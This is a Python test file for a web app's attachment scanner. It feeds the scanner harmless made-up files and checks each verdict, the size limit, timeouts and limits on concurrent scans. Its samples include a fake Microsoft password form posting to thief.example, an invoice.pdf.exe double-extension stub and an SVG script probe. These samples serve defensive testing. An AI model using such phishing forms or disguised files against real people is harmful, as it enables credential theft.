"""Attachment scanning: harmless made-up files go through the real endpoint. Free, and needs no internet.

Run from the project folder:  venv/bin/python tests/scan_test.py
"""
import io, logging, os, sys, time, zipfile
from concurrent.futures import ThreadPoolExecutor
from urllib.parse import quote

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
import no_limits, home
home.app.logger.setLevel(logging.CRITICAL)
results = []

def scan(name, data):
    response = home.app.test_client().post("/api/scan/attachment", data=data, headers={"X-File-Name": quote(name)},
                                           content_type="application/octet-stream")
    return response.status_code, response.get_json()

def expect(name, ok, detail=""):
    results.append(bool(ok))
    print("PASS" if ok else "FAIL", name, "" if ok else detail)

def zipped(name, data):
    file = io.BytesIO()
    with zipfile.ZipFile(file, "w") as z:
        z.writestr(name, data)
    return file.getvalue()

LOGIN = b"<h1>Microsoft</h1><form action='https://thief.example/x' method=post><input type=password name=p></form>"
for want, name, data in (
    ("safe", "class_video.html", b"<html><body><h1>Chamber music</h1><video src='a.mp4' controls></video></body></html>"),
    ("safe", "notes.txt", b"See you at 7"),
    ("safe", "photos.zip", zipped("notes.txt", b"hello")),
    ("danger", "invoice.html", LOGIN),
    ("danger", "invoice.zip", zipped("invoice.html", LOGIN)),
    ("danger", "invoice.pdf.exe", b"MZ" + b"\0" * 200),
    ("suspicious", "r\u00e9sum\u00e9 \u65e5\u672c.svg", b"<svg xmlns='http://www.w3.org/2000/svg'><script>alert(1)</script></svg>"),
):
    code, out = scan(name, data)
    expect(f"{name} is {want}", code == 200 and out["level"] == want and (want == "safe" or out["reasons"]), (code, out))

expect("too big", scan("a.txt", b"a" * (home.MAX_SCAN_SIZE + 1))[0] == 413)
expect("empty", scan("a.txt", b"")[0] == 400)
expect("no name", home.app.test_client().post("/api/scan/attachment", data=b"hi").status_code == 200)

start = time.time()
code, out = scan("a.html", b"<a " * 1_300_000)
expect("a page made to be slow isn't called safe", code == 422 or out["level"] != "safe", (code, out))
expect("and finishes in time", time.time() - start < home.MAX_SCAN_SECONDS + 2, time.time() - start)

home.MAX_SCAN_SECONDS = 0.01
code, out = scan("a.txt", b"hello")
expect("a scan that takes too long isn't called safe", code == 422 and "level" not in out, (code, out))
home.MAX_SCAN_SECONDS = 20

with ThreadPoolExecutor(6) as pool:
    codes = [code for code, _ in pool.map(lambda _: scan("a.html", b"<a " * 300_000), range(6))]
expect("extra scans are turned away, not queued", codes.count(200) >= 2 and 503 in codes, codes)
expect("and scanning works again after", scan("a.txt", b"hello")[0] == 200)

print(f"\n{sum(results)}/{len(results)} passed")
sys.exit(0 if all(results) else 1)
